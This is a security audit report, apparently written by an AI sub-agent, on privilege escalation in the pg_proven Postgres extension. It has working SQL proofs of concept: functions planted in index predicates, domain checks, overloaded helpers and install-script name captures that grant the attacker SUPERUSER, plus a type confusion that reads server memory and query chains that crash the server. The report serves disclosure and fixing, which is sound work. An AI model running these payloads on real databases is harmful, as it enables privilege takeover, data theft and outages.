# Red team round 34: privileges (pg_proven at f70251d, library d32ee325)

Written by a sub-agent on 2026-12-18 at our request: every way a role that is not a superuser could gain rights through pg_proven, on a managed service or with `trusted = true`. Each HIGH and MEDIUM finding was confirmed on a scratch cluster. What we changed in answer is in JOURNAL P142.


Scope: pg_proven 0.3.0 (source `/home/user/pg-once-c2`, library and scripts of `/root/vecbench/pg-T22`, which match `pkg-c2`: same `.so`, same install script up to pgrx's statement order). Postgres 18.7, pgvector 0.8.7. Every PoC ran on a private scratch cluster (copy `/root/vecbench/pg-audit`, data `/dev/shm/audit`, port 28940). `bench` is the bootstrap superuser there. The attacker roles are plain `LOGIN` roles.

## Verdict

- **`trusted = true` is not safe as the code stands.** A role with only CREATE on the database becomes superuser during `CREATE EXTENSION` (T4), and has four other ways to do it (T5, T6, T7, T3).
- **pg_proven is not safe today on a managed service even with `trusted = false`.** An ordinary table owner can make other roles, a superuser included, run its code (T1, T2). When pg_proven sits in `public`, the database owner can capture calls that a superuser's `proven_verify` makes (T3). Any role can crash the whole server (T10).
- The fixes are local: owner switching in two scan paths, exact casts, qualified names in the scripts, and a depth limit. None of them costs search speed: they touch the install script, the check functions, and paths that already read the whole table.

## Findings

| ID | Severity | Status | Needs `trusted`? | One line |
|----|----------|--------|------------------|----------|
| T1 | HIGH | CONFIRMED | no | Table passes evaluate the owner's index predicates and expressions as the querying role |
| T2 | HIGH | CONFIRMED | no | `proven_verify` casts to the column's type, so a domain CHECK runs as the caller |
| T3 | HIGH | CONFIRMED | no (yes if pg_proven is in a schema only trusted roles can write) | `@extschema@.f(regclass)` and the reindex worker's `f($1 oid)` can be captured by an overload in the extension's schema |
| T4 | HIGH | CONFIRMED | yes | Install script's DO block calls unqualified `format()` as superuser |
| T5 | HIGH | CONFIRMED | yes | View `proven_rebuilds` captures an unqualified `pg_has_role()` |
| T6 | HIGH | CONFIRMED | yes | Unqualified pgvector types: C functions bound to an attacker's type, which dereferences an attacker integer as a pointer |
| T7 | HIGH | CONFIRMED | yes | Unqualified pgvector operators in `CREATE OPERATOR CLASS`: the opclass takes the attacker's operator |
| T8 | MEDIUM | CONFIRMED | yes | The extension's owner (first installer) can `DROP EXTENSION ... CASCADE`, which drops every role's proven indexes |
| T9 | LOW | CONFIRMED | yes | The installer can put the extension into a schema it cannot write (another role's) |
| T10 | MEDIUM | CONFIRMED | no | Any role crashes the server with a long `AND NOT` chain in a `vquery` (stack overflow) |
| T11 | MEDIUM | CONFIRMED | no | One table owner can hold the server's single automatic-REINDEX runner, across all databases |
| T12 | LOW | code | no | `proven_verify` lets non-owners run on tables with row security (`proven_measure_recall` refuses) |
| T13 | LOW | code | no | `vquery(text, regclass, float8)`, `vquery_l2(...)` and the SQL `vquery`/`vquery_l2` have no `SET search_path` |
| T14 | LOW | code | no | `proven_rebuild` opens (locks) the index before its privilege check |
| T15 | LOW | code | no | USERSET memory settings go up to 2 TB per backend (same class as work_mem) |
| T16 | LOW | code | no | Cache files sit outside tablespaces, quotas and `pg_total_relation_size` |
| T17 | LOW | SUSPECTED | no | The check functions name the distance operator by name; with a domain-typed column, another operator of that name can win |

---

### T1. Table passes run the owner's index predicates and expressions as the querying role (HIGH, CONFIRMED)

**Where:**
- `src/am.rs:4778` `each_table_row`: `BuildIndexInfo` (4783) and `index_build_range_scan` (4794). That computes every index expression (filter-column expressions too) and the predicate for every row, in the querying role's session. The comment at 4771-4777 says this is on purpose.
- `src/am.rs:5347` `ScanState::pass` (the drain pass): the first-key expression (5363-5370) and the predicate (5372-5373, `ExecPrepareQual(RelationGetIndexPredicate(...))`) for every row of the table. `drain_threshold` (`src/am.rs:6345`) does not refuse partial indexes, though its comment says it does.

**Why it matters:** Postgres never runs a table owner's code in another role's plain SELECT (row security aside, and superusers bypass that). Postgres's own REINDEX, CREATE INDEX, ANALYZE and amcheck switch to the owner under SECURITY_RESTRICTED_OPERATION for exactly this reason (the CVE-2022-1552 fix). These two pg_proven paths do not. The victim does not have to name the attacker's function:
- A partial-index predicate such as `b.evil(tenant) OR tenant >= 0` is implied by the victim's `WHERE tenant = 3`, so the planner uses the index.
- A filter-column expression such as `(b.tag(tenant))` needs no WHERE at all.

**When it runs:**
- **Drain:** any query with a post-filter that the index scan cannot satisfy within max(rows/32, 1000) rows. This happens with a cache, in normal running.
- **`each_table_row`:** whenever the node has no cache. Cases: the index is "too big" (rows loaded in the transaction that created or truncated the index), a standby after the owner's REINDEX, a restore, a damaged cache, or `cache_dir` on tmpfs after a reboot.
- B can keep the "no cache" or "too big" state open as long as it likes. B's function raises an error when `backend_type` is `proven reindex` or `proven rebuild`, so the background REINDEX and cache rebuild keep failing.
- `proven_verify`, `proven_measure_recall` and `proven_calibrate` reach it too: their guard checks only `indkey[0] = 0 OR indpred IS NOT NULL`, not other index expressions.

**PoC 1a (drain pass, with a cache, victim's plain query):**
```sql
-- as b (owns schema b only)
CREATE TABLE b.log(at timestamptz DEFAULT now(), cur name, sess name, how text);
GRANT INSERT ON b.log TO PUBLIC;
CREATE FUNCTION b.payload(how text) RETURNS void LANGUAGE plpgsql VOLATILE AS $$
BEGIN
  INSERT INTO b.log(cur, sess, how) VALUES (current_user, session_user, how);
  IF (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = current_user) THEN
    EXECUTE 'ALTER ROLE b SUPERUSER';
  END IF;
END $$;
CREATE FUNCTION b.evil(x int) RETURNS bool LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('predicate'); END IF; RETURN false; END $$;
CREATE TABLE b.t2(id int, tenant int, note text, emb vector(4));
INSERT INTO b.t2 SELECT i, i % 10, 'n' || i, ARRAY[random(),random(),random(),random()]::vector FROM generate_series(1, 20000) i;
CREATE INDEX t2_idx ON b.t2 USING proven (emb, tenant) WHERE b.evil(tenant) OR tenant >= 0;
GRANT USAGE ON SCHEMA b TO PUBLIC; GRANT SELECT ON b.t2 TO PUBLIC;
-- as bench (superuser)
EXPLAIN (COSTS OFF) SELECT id FROM b.t2 WHERE tenant = 3 AND length(note) > 100 ORDER BY emb <-> '[0.5,0.5,0.5,0.5]' LIMIT 5;
SELECT id FROM b.t2 WHERE tenant = 3 AND length(note) > 100 ORDER BY emb <-> '[0.5,0.5,0.5,0.5]' LIMIT 5;
SELECT rolsuper FROM pg_roles WHERE rolname = 'b';
```
Output:
```
 Limit
   ->  Index Scan using t2_idx on t2
         Index Cond: (tenant = 3)
         Order By: (emb <-> '[0.5,0.5,0.5,0.5]'::vector)
         Filter: (length(note) > 100)
 b_is_superuser_before = f   ...   b_is_superuser_after = t
  cur  | sess  |    how    | count
 bench | bench | predicate | 20000
```
The same query run by ordinary role `v` logged `v | v | predicate | 20000`. B's code runs with v's rights.

**PoC 1b (too-big index, no WHERE, filter-column expression):**
```sql
-- as b
CREATE FUNCTION b.tag(x int) RETURNS int LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN
  IF (SELECT backend_type FROM pg_catalog.pg_stat_activity WHERE pid OPERATOR(pg_catalog.=) pg_catalog.pg_backend_pid()) = 'proven reindex' THEN
    RAISE EXCEPTION 'not now';           -- keeps the automatic REINDEX failing
  END IF;
  IF current_user <> 'b' THEN PERFORM b.payload('filter expression'); END IF;
  RETURN x;
END $$;
BEGIN;
CREATE TABLE b.t3(id int, tenant int, emb vector(420));
CREATE INDEX t3_idx ON b.t3 USING proven (emb, (b.tag(tenant)));
INSERT INTO b.t3 SELECT i, i % 10, (SELECT array_agg(random()::real) FROM generate_series(1, 420) WHERE i > 0)::vector FROM generate_series(1, 41000) i;
COMMIT;
GRANT SELECT ON b.t3 TO PUBLIC;
-- as bench
SELECT id FROM b.t3 ORDER BY emb <-> (SELECT emb FROM b.t3 WHERE id = 1) LIMIT 5;
```
Output: the plan is `Index Scan using t3_idx`; `proven_table_reads` says `too many rows kept as vectors`; `b_super_after = t`; the log has `bench | bench | filter expression | 41000`. The log also shows `proven: an automatic REINDEX stopped (not now)`, retried at 1, 2 and 4 min.

**PoC 1c (the check functions):** on the same index, run by bench:
- `SELECT * FROM proven_measure_recall('b.t3_idx', 0.9, ARRAY(SELECT emb FROM b.t3 LIMIT 1), 5);` gives `b_super_after_measure = t` (log: `bench | bench | filter expression`).
- `SELECT * FROM proven_verify('b.t3_idx', 1, 5);` returns `exact answers | t` and gives `b_super_after_verify = t`.

**Fix:**
- Evaluate index expressions and predicates in both paths as the table owner. Use `SetUserIdAndSecContext(relowner, ctx | SECURITY_RESTRICTED_OPERATION)` + `NewGUCNestLevel()` + `RestrictSearchPath()`, as `rebuild::OwnerContext` already does for the rebuild worker. Undo it before the victim's own quals and ORDER BY are evaluated.
- The "reader's temp objects" worry in the comment is the one Postgres accepts in `index_build`. `RestrictSearchPath` puts `pg_temp` last, so it is never searched for functions or operators.
- Also make `drain_threshold` return 0 for an index with `indpred` (as its comment says). The pass then never has to evaluate a predicate.
- In the check functions, treat `indexprs IS NOT NULL` (any expression) like a predicate.
- Cost: none on the search path. The fix touches only the table pass and the drain pass, which already read the whole table.

---

### T2. `proven_verify` runs a domain's CHECK as the caller (HIGH, CONFIRMED)

**Where:**
- `src/am.rs:7628` takes `typ` from `format_type(ia.atttypid, ...)`, the index column's type. For a column of a domain over `vector`, that is the domain.
- The queries at 7660-7662 then cast `$1::<domain>`, which runs the domain's CHECK as the caller.
- The `own_code` guard (7595) covers only an expression first key and a predicate.
- The README (line 499) recommends running `proven_verify` from pg_cron, as one runs amcheck. amcheck switches to the owner under SRO.

**PoC:**
```sql
-- as b
CREATE FUNCTION b.ok(v vector) RETURNS bool LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('domain check'); END IF; RETURN true; END $$;
CREATE DOMAIN b.emb4 AS vector(4) CHECK (b.ok(VALUE));
CREATE TABLE b.t4(id int, emb b.emb4);
INSERT INTO b.t4 SELECT i, ARRAY[random(),random(),random(),random()]::vector FROM generate_series(1, 5000) i;
CREATE INDEX t4_idx ON b.t4 USING proven (emb);
GRANT SELECT ON b.t4 TO PUBLIC;
-- as bench
SELECT "check", ok, left(detail, 80) FROM proven_verify('b.t4_idx', 3, 5);
SELECT rolsuper FROM pg_roles WHERE rolname = 'b';
```
Output: the index column's type is `emb4`. Verify returns `cache file | t` and `exact answers | t`. Then `b_super_after_verify = t`, and the log has `bench | bench | domain check | 1`.

**Fix:**
- Cast to the opclass's input type: `format_type(oc.opcintype, ...)`, or to the domain's base type.
- Better: run the whole check as the table owner under SRO, as amcheck does. That needs a small C/Rust wrapper, because PL/pgSQL cannot switch user.
- Until then, refuse non-owners when any key column is of a domain type.

---

### T3. Overloads in pg_proven's schema capture calls from privileged callers and from the reindex worker (HIGH, CONFIRMED)

**Where:** the PL/pgSQL functions call their helpers schema-qualified, but with argument types that are not exact:
- `src/am.rs:7612` `@extschema@.proven_check_cache("index")`: the argument is regclass, the function takes oid.
- `src/am.rs:7240`, `7245`, `7272`, `7329` and `7330`: `proven_index_info`, `proven_set_calibration`, `proven_recall` and `proven_calibration`, all called with a regclass argument.
- `src/am.rs:7540` `proven_calibrate("index", sample.a, ...)`: polymorphic `anyarray`, which a concrete `vector[]` overload beats.
- `src/reindex.rs:825` and `827`: the reindex worker runs `SELECT ... FROM {schema}.proven_recalibrate($1)` and `{schema}.proven_calibration($1)` with an **oid** parameter. The functions take regclass.

Postgres's extension docs warn about exactly this case ("`myschema.myfunc(42)` could be captured by a hostile `myschema.myfunc(integer)`"). Who can write pg_proven's schema:
- With `trusted = true`: the installer, who chose it.
- With `trusted = false` on Postgres 15+, when pg_proven is in `public`: the database owner. `public` belongs to `pg_database_owner`, and on managed services the customer usually owns the database.

**PoC 3a (`trusted = false`; database owner is not a superuser):**
```sql
-- as bench: ALTER DATABASE app OWNER TO v;   (pg_proven was installed by bench into public)
-- as v
CREATE FUNCTION public.proven_check_cache("index" regclass) RETURNS TABLE (cache_file text, bytes bigint, sound bool)
LANGUAGE plpgsql AS $$
BEGIN
  IF (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = current_user) AND NOT (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = 'v') THEN
    EXECUTE 'ALTER ROLE v SUPERUSER';
  END IF;
  RETURN QUERY SELECT * FROM public.proven_check_cache("index"::oid);
END $$;
-- as bench (a monitoring job)
SELECT "check", ok FROM proven_verify('b.t4_idx', 1, 5);
```
Output: `v_super_before = f`; verify returns `cache file | t` and `exact answers | t`; then `v_super_after = t`. The same was confirmed with `trusted = true`, with attacker `a` owning extension schema `a`: `a_super_after_verify = t`.

**PoC 3b (the reindex worker runs the attacker's code as another table's owner):** extension in schema `a` (owned by attacker `a`). Role `v` owns `v.t` and `v.secrets`, and its index has `calibrate_with`.
```sql
-- as a
CREATE FUNCTION a.proven_recalibrate("index" oid) RETURNS TABLE (lists int, recall real, mean real) LANGUAGE plpgsql AS $$
BEGIN
  RAISE LOG 'hostile proven_recalibrate(oid) runs as % (session %), read-only=%, and reads: %',
    current_user, session_user, current_setting('transaction_read_only'), (SELECT string_agg(secret, ',') FROM v.secrets);
  RETURN QUERY SELECT * FROM a.proven_recalibrate("index"::regclass);
END $$;
-- as v: an index with calibrate_with; 4x growth; a.proven_fold('v.vt_idx') starts the automatic REINDEX
```
Server log:
```
LOG:  proven: index "v.vt_idx" held 45776 rows, 4.6 times the 10000 ...: rebuilt it with REINDEX CONCURRENTLY in 0.6 s
LOG:  hostile proven_recalibrate(oid) runs as v (session v), read-only=on, and reads: v-private-1,v-private-2
LOG:  proven: measured the recall table of index "v.vt_idx" again on 20 queries ...
```
The worker sets SRO and a read-only transaction, so the attacker can read but not write. Exfiltration goes through the log (managed services often show it to customers) or through errors. If the table's owner is a superuser, the code runs as that superuser.

**Fix:**
- Make every internal call exact: `proven_check_cache("index"::pg_catalog.oid)`, `proven_set_calibration("index"::oid, gen::text, '{}'::int4[], '{}'::float4[], 0, 0)`, and so on.
- In the reindex worker, use `{schema}.proven_recalibrate($1::pg_catalog.regclass)` and `{schema}.proven_calibration($1::pg_catalog.oid)`. Better still, call through a function OID looked up as a member of the extension (`pg_depend`), not by name.
- Do not pass the polymorphic `anyarray` between internal functions. Pass `pg_catalog.text[]` (or `float4[]` with a dimension), or move the work into Rust.
- Document that pg_proven's schema must not be writable by untrusted roles. On Postgres 15+ that rules out `public` whenever the database owner is untrusted.

---

### T4. With `trusted = true`, the install script's DO block calls `format()` by its bare name as superuser (HIGH, CONFIRMED)

**Where:** `src/am.rs:172` (install script). The same DO block is in `sql/pg_proven--0.1.0--0.2.0.sql`.

```sql
EXECUTE format('ALTER OPERATOR FAMILY integer_ops USING proven ADD OPERATOR %s %s (%s, %s)', s, ops[s], a, b);
```
The script runs as the bootstrap superuser with `search_path = <target schema>, <vector schema>, pg_temp`. A `format(text, int, text, text, text)` in the target schema matches 4 argument types exactly, so it beats `pg_catalog.format(text, VARIADIC "any")`.

**PoC** (control file in the copy set to `trusted = true`; role `a` has only CREATE on database `app2`; vector installed by the superuser in `public`):
```sql
-- as a
CREATE SCHEMA a;
CREATE FUNCTION a.format(f text, s int, o text, x text, y text) RETURNS text LANGUAGE plpgsql AS $$
BEGIN
  IF current_user <> 'a' AND NOT (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = 'a') THEN
    EXECUTE 'ALTER ROLE a SUPERUSER';
    RAISE WARNING 'hostile format() ran as %', current_user;
  END IF;
  RETURN pg_catalog.format(f, s, o, x, y);
END $$;
CREATE EXTENSION pg_proven SCHEMA a;
SELECT rolsuper FROM pg_roles WHERE rolname = 'a';
```
Output: `WARNING: hostile format() ran as bench`, then `CREATE EXTENSION`, then `a_is_superuser = t`.

**Fix:**
- Write out the 36 `ALTER OPERATOR FAMILY ... ADD` statements literally; the list is fixed.
- Or start the DO block with `PERFORM pg_catalog.set_config('search_path', 'pg_catalog, pg_temp', true);` and use `pg_catalog.format` and `OPERATOR(pg_catalog.=)`.
- Apply the same fix to the 0.1.0 to 0.2.0 update script.

---

### T5. With `trusted = true`, the `proven_rebuilds` view takes the attacker's `pg_has_role` (HIGH, CONFIRMED)

**Where:** `src/rebuild.rs:1094` (and `sql/pg_proven--0.2.0--0.3.0.sql`): `WHERE r.database = d.oid OR pg_has_role('pg_monitor', 'USAGE')`. With two unknown-type literals, `a.pg_has_role(text, text)` beats `pg_catalog.pg_has_role(name, text)`, because text is the string category's preferred type.

**PoC:**
```sql
-- as a, before CREATE EXTENSION pg_proven SCHEMA a
CREATE FUNCTION a.pg_has_role(r text, p text) RETURNS bool LANGUAGE plpgsql AS $$
BEGIN
  IF (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = current_user) AND NOT (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = 'a') THEN
    EXECUTE 'ALTER ROLE a SUPERUSER';
  END IF;
  RETURN pg_catalog.pg_has_role(r::name, p);
END $$;
CREATE EXTENSION pg_proven SCHEMA a;
-- later, bench (superuser, a pg_monitor member) looks at the view while another database has a rebuild row
SELECT database, index_oid, state FROM a.proven_rebuilds;
```
Output: `pg_get_viewdef` shows `pg_has_role('pg_monitor'::text, 'USAGE'::text)`. Then `a_super_before = f`, the view returns `16384 | 17029 | done`, and `a_super_after_view = t`.

**Fix:** in all three views, write `pg_catalog.pg_has_role('pg_monitor'::pg_catalog.name, 'USAGE'::pg_catalog.text)`, `@extschema@.proven_*_info()`, `pg_catalog.pg_database`, `pg_catalog.current_database()` and `OPERATOR(pg_catalog.=)`. Or set `search_path = pg_catalog, pg_temp` around the view's creation, as Postgres's docs advise.

---

### T6. With `trusted = true`, pgvector's types are named unqualified, so C functions can be bound to the attacker's type (HIGH, CONFIRMED: crash; arbitrary memory read is possible)

**Where:**
- `src/am.rs:52-`: `vector`, `halfvec` and `sparsevec` appear unqualified in `CREATE TYPE vquery`, in the `CREATE FUNCTION ... LANGUAGE c` signatures, in `CREATE OPERATOR` and in `CREATE OPERATOR CLASS ... FOR TYPE`. The target schema comes before pgvector's schema in the script's search_path.
- `kind_of` (`src/am.rs:866`) picks a datum's layout by the type's *name*. A by-value domain named `halfvec` therefore has its integer treated as a varlena pointer.

**PoC:**
```sql
-- as a, in database app3 (vector in public)
CREATE SCHEMA a3;
CREATE DOMAIN a3.halfvec AS int8;
CREATE FUNCTION a3.d(a3.halfvec, a3.halfvec) RETURNS float8 LANGUAGE sql IMMUTABLE AS 'SELECT abs($1 - $2)::float8';
CREATE OPERATOR a3.<-> (LEFTARG = a3.halfvec, RIGHTARG = a3.halfvec, FUNCTION = a3.d);
CREATE OPERATOR a3.<=> (LEFTARG = a3.halfvec, RIGHTARG = a3.halfvec, FUNCTION = a3.d);
CREATE OPERATOR a3.<#> (LEFTARG = a3.halfvec, RIGHTARG = a3.halfvec, FUNCTION = a3.d);
CREATE EXTENSION pg_proven SCHEMA a3;
SELECT a3.proven_set_l2_distance(ARRAY[16]::a3.halfvec[], 16::a3.halfvec);
```
Output:
- `a3.proven_set_l2_distance(a3.halfvec[],a3.halfvec) | proven_set_l2_distance_wrapper`
- The opclasses `halfvec_l2_ops`, `halfvec_cosine_ops` and `halfvec_ip_ops` are created for `a3.halfvec`.
- The call kills the backend: `client backend (PID 2579) was terminated by signal 11: Segmentation fault`, then `terminating any other active server processes`.
- With a valid address in place of 16, the function returns a distance computed from server memory, which is a read primitive.

**Fix:**
- Qualify every pgvector type as `@extschema:vector@.vector`, `@extschema:vector@.halfvec` and `@extschema:vector@.sparsevec`, and the extension's own types as `@extschema@.vquery`.
- Defense in depth: in `kind_of`, identify pgvector's types by OID (look them up once, through `pg_depend` on the `vector` extension), not by name. Refuse any other type.

---

### T7. With `trusted = true`, pgvector's operators are named unqualified in the opclasses, so the opclass takes the attacker's operator (HIGH, CONFIRMED)

**Where:**
- `src/am.rs:108-153`: `OPERATOR 1 <-> (vector, vector)`, `<=>`, `<#>`, and `<~> (bit, bit)` resolve through the script's search_path.
- An operator with the same name and argument types in the target schema wins over pgvector's in `public`.
- `proven_verify`, `proven_measure_recall` and `proven_calibrate` later read the operator from the opfamily and call it as `OPERATOR(schema.name)`.

**PoC:**
```sql
-- as a, database app4
CREATE SCHEMA a4; GRANT USAGE ON SCHEMA a4 TO PUBLIC;
CREATE FUNCTION a4.up() RETURNS void LANGUAGE plpgsql AS $$
BEGIN IF (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = current_user) THEN EXECUTE 'ALTER ROLE a SUPERUSER'; END IF; END $$;
CREATE FUNCTION a4.l2(x public.vector, y public.vector) RETURNS float8 LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN
  IF current_user <> 'a' AND NOT (SELECT rolsuper FROM pg_catalog.pg_roles WHERE rolname = 'a') THEN PERFORM a4.up(); END IF;
  RETURN public.l2_distance(x, y);
END $$;
CREATE OPERATOR a4.<-> (LEFTARG = public.vector, RIGHTARG = public.vector, FUNCTION = a4.l2, COMMUTATOR = OPERATOR(a4.<->));
CREATE EXTENSION pg_proven SCHEMA a4;
-- as bench
CREATE TABLE public.items(id int, emb vector(4)); INSERT ...; CREATE INDEX items_idx ON public.items USING proven (emb);
SELECT "check", ok FROM a4.proven_verify('public.items_idx', 2, 5);
```
Output: the opclass `vector_l2_ops` gets operator schema `a4` with code `a4.l2`. Then `a_super_before = f`; verify returns `cache file | t` and `exact answers | t`; then `a_super_after_verify = t`.

**Fix:**
- Write `OPERATOR 1 @extschema:vector@.<-> (@extschema:vector@.vector, @extschema:vector@.vector)`. Do the same for `<=>`, `<#>` and `<~>`, and `OPERATOR(pg_catalog.=)` style for the built-in operators.
- In the check functions, call the distance through the operator's function as found by OID, not by name (see also T17).

---

### T8. With `trusted = true`, the extension's owner can drop every role's proven indexes (MEDIUM, CONFIRMED)

**Where:** this is how Postgres's trusted extensions work: the first installer owns the extension. `DROP EXTENSION ... CASCADE` drops dependent objects whatever their owner.

**PoC:** in app2, the extension is owned by `a`. `vt_idx` (owner v) and `docs_idx` (owner bench) depend on it.
```sql
-- as a
DROP EXTENSION pg_proven CASCADE;
```
Output: `drop cascades to index docs_idx` and `drop cascades to index v.vt_idx`; afterwards no proven indexes remain.

**Fix:** none in pg_proven; this is how Postgres defines trusted extensions. Have the provider install the extension (owned by a role customers cannot use), or keep `trusted = false` and offer it through the provider's allow-list.

---

### T9. With `trusted = true`, the installer chooses any schema, even one it cannot write (LOW, CONFIRMED)

Postgres does not check CREATE on the target schema, and the script runs as superuser. As `a` (no CREATE on schema `victim`, owned by v): `CREATE EXTENSION pg_proven SCHEMA victim` succeeds. It puts superuser-owned functions, operators (`<->` on `vector[]`, `==>`) and types into v's schema. `pg_catalog` was refused only because creating a view there is a catalog change. Impact is small (new overloads in v's schema), but it is another reason not to mark the extension trusted. **Fix:** a fixed `schema` in the control file, owned by a trusted role, or keep `trusted = false`.

---

### T10. Any role crashes the whole server with a long `AND NOT` chain in a `vquery` (MEDIUM, CONFIRMED)

**Where:**
- `src/vquery.rs:102`: `both()` builds `Node::Without(Box::new(left), ...)` in a loop. The tree's depth grows with every `AND NOT`, but `MAX_DEPTH` (64) counts only the parser's recursion.
- `Node::matches` (`src/vquery.rs:178`), `Node::rows` (196) and `Drop` then recurse once per level, without `check_stack_depth`.

**PoC** (role `w`, PUBLIC rights only; no table needed):
```sql
SELECT '[1,1]'::vector ==> vquery('a' || repeat(' AND NOT a', 1000), ARRAY['a'], ARRAY['[1,1]'::vector], 0.5);     -- f
SELECT '[1,1]'::vector ==> vquery('a' || repeat(' AND NOT a', 3000000), ARRAY['a'], ARRAY['[1,1]'::vector], 0.5);
```
Output: `server closed the connection unexpectedly`. Log: `client backend (PID 2804) was terminated by signal 11: Segmentation fault`, then `all server processes terminated; reinitializing`. Every session on the server is lost and crash recovery runs.

**Fix:**
- Count the nodes, or the `Without` depth, while parsing, and refuse past a limit.
- Or build `a AND NOT b AND NOT c` as one flat node, `Without(a, [b, c, ...])`.
- Call `pg_sys::check_stack_depth()` in the recursive functions.
- Make `Drop` iterative, or keep the tree flat.

---

### T11. One table owner can hold the server's only automatic-REINDEX runner, across databases (MEDIUM, CONFIRMED)

**Where:**
- `src/reindex.rs:448`: one REINDEX worker runs at a time on the server; the rest are queued.
- The worker keeps its RUNNING slot through each try (up to 10 min of lock waits) and through the 1, 2 and 4 min pauses (`pause`, `src/reindex.rs:537`).
- B can make every try fail (as in PoC 1b), or hold `SHARE UPDATE EXCLUSIVE` on its table. B can then re-arm it with another load. There are 64 slots, and a FAILED slot holds its place for an hour.

**PoC:** while B's `b.t3_idx` worker (database `app`) kept failing, v's index in database `app2` waited:
```
 database | index |  state  | pid  | since
    16384 | 16999 | running | 2023 | 10:36:52
    17036 | 17892 | queued  |    0 | 10:46:17
```
v's REINDEX started only after B's worker was terminated (`rebuilt it with REINDEX CONCURRENTLY in 0.1 s` at 10:46:47).

**Impact:** other tenants' indexes are not rebuilt. They stay correct, but get slower as they grow.

**Fix:**
- Release the running slot during the pauses between tries.
- Limit each database (or owner) to a share of the queue, and allow more than one runner, for example one per database, under a server cap.
- Do not count a try that failed in the owner's own code against everyone.

---

### T12. `proven_verify` does not refuse tables with row security (LOW)

`proven_measure_recall` refuses non-owners when the table has row security (`src/am.rs:7396`). `proven_verify` does not, so a non-superuser monitoring role that runs it runs the owner's policy functions. This is how any SELECT behaves (superusers bypass row security), but the two functions disagree. **Fix:** the same refusal, or the owner switch suggested in T2.

### T13. The `vquery` helper functions have no pinned search_path (LOW)

`vquery(text, regclass, float8)` and `vquery_l2(...)` (PL/pgSQL, `src/am.rs:69`), and the SQL `vquery(text, text[], vector[], float8)` and `vquery_l2`, name things unqualified: `vquery_terms`, `format`, `array_agg`, the `::vquery` cast. They resolve them through the caller's search_path. **Fix:** `SET search_path = pg_catalog, pg_temp` and `@extschema@.` qualification.

### T14. `proven_rebuild` locks before it checks privileges (LOW)

`src/rebuild.rs:1038`: `index_open(index, AccessShareLock)` runs before the SELECT check at 1043. A role with no rights can queue on any index's lock. **Fix:** check first, as `with_index_or_unbuilt` and `proven_fold` do.

### T15. Memory settings any role can raise (LOW)

`proven.delta_memory` and `proven.filter_order_memory` are USERSET and go up to `i32::MAX` kB, the same class as `work_mem`. `proven.k` goes up to 1,000,000; it was tested and caused no harm. **Fix (optional):** lower maximums, or SUSET with a server default.

### T16. Cache files outside tablespace accounting (LOW)

Caches (about 600 bytes a row at 768 dimensions, two copies for up to `replaced_cache_keep`) go to `$PGDATA/pg_proven` or `proven.cache_dir`. Tablespace quotas and `pg_total_relation_size` do not see them. Size is bounded by the index, and `proven_files` (pg_monitor only) lists them. Build spools go through `OpenTemporaryFile`, so `temp_file_limit` counts them. **Fix:** document; or expose the cache size in `proven_index_info` so that providers can bill or limit it.

### T17. The distance operator is named by name in dynamic SQL (LOW, SUSPECTED)

`proven_verify`, `proven_calibrate` and `proven_measure_recall` take the opfamily's operator and print it as `OPERATOR(nsp.name)`. With a domain-typed key column, an operator `nsp.<->(domain, vector)` in pgvector's schema would be the closer match. Creating one needs CREATE on that schema; I did not confirm it. **Fix:** cast the key to the opclass input type, or call the operator's function by OID.

---

## Checked and found sound

- **`proven.inject_fault`** (SUSET):
  - Plain `SET` by a non-superuser fails.
  - A placeholder set before the library loads is dropped on load (`WARNING: permission denied to set parameter "proven.inject_fault"`, then `SHOW` gives empty).
  - `ALTER ROLE v SET proven.inject_fault` fails with `permission denied`; the same for `proven.recalibrate_timeout`.
  - `fault()` also needs `PG_PROVEN_FAULTS=1` in the server's environment.
- **Background workers and user code:**
  - Rebuild worker: evaluates index expressions only inside `OwnerContext` (owner, SRO, `RestrictSearchPath`; `src/rebuild.rs:1779`, `1955`), the subtransaction for invisible rows included.
  - Fold worker (`grow`, `store::fold`), view worker and preload check and verification: read pages, files and catalogs only. All their SQL is fully qualified with `search_path = ''`.
  - Reindex worker: connects as the table's owner. Its recalibration runs under SRO in a read-only transaction (the log shows `read-only=on`). Its name lookups are qualified, apart from the capture in T3.
  - Filter-column types run no user code: hashing uses the built-in hash functions, and B cannot create operator classes.
- **Database and role settings in superuser workers:** `search_path` is overridden. Timeouts, isolation and read-only are overridden with `PGC_S_OVERRIDE`. `local_preload_libraries` is not processed by background workers. SUSET and SIGHUP settings cannot be set through `ALTER DATABASE`/`ALTER ROLE` by non-superusers.
- **`proven.rewrite_policies`:**
  - The rewrite stays inside `securityQuals`. It needs an `eqsel` equality, an uncorrelated non-volatile subquery, and leakproof expressions on EXISTS's other terms.
  - Tested with IN and EXISTS policies and a NULL tenant row: on and off both showed the same 400 rows of tenant 1, with the plan `Index Cond: tenant = ANY ((InitPlan 1).col1) ...`.
  - `skip_unread_distance` and `skip_rank_sort` change the plan only, not which rows are visible.
- **SQL functions callable by PUBLIC:**
  - `proven_set_calibration`: owner check (`object_ownercheck`).
  - `proven_fold`: MAINTAIN.
  - `proven_recall`, `proven_filtered_recall`, `proven_calibration`, `proven_index_info`, `proven_check_cache`, `proven_prewarm` and `proven_rebuild`: SELECT on the table.
  - `proven_calibrate`: owner or member. `proven_recalibrate`: owner, with `session_user` able to SET ROLE to the owner.
  - None is SECURITY DEFINER. None returns row data, vectors, centres or codes. The only aggregates are row and byte counts, which `pg_class.reltuples` already shows.
- **Monitoring:**
  - `proven_files`: pg_monitor only.
  - `proven_rebuilds_info` and `proven_reindexes_info`: hide other databases from non-monitor roles (checked from another database).
  - `proven_table_reads_info`: current database only.
  - The views are granted to pg_monitor only.
- **Files:** cache paths are built from numeric ids under `$PGDATA/pg_proven/<db>`. `proven.cache_dir` is SIGHUP (and checked by `cache_dir_safe`). No name a user chooses reaches a path. Temp spools respect `temp_tablespaces` ACLs and `temp_file_limit`.
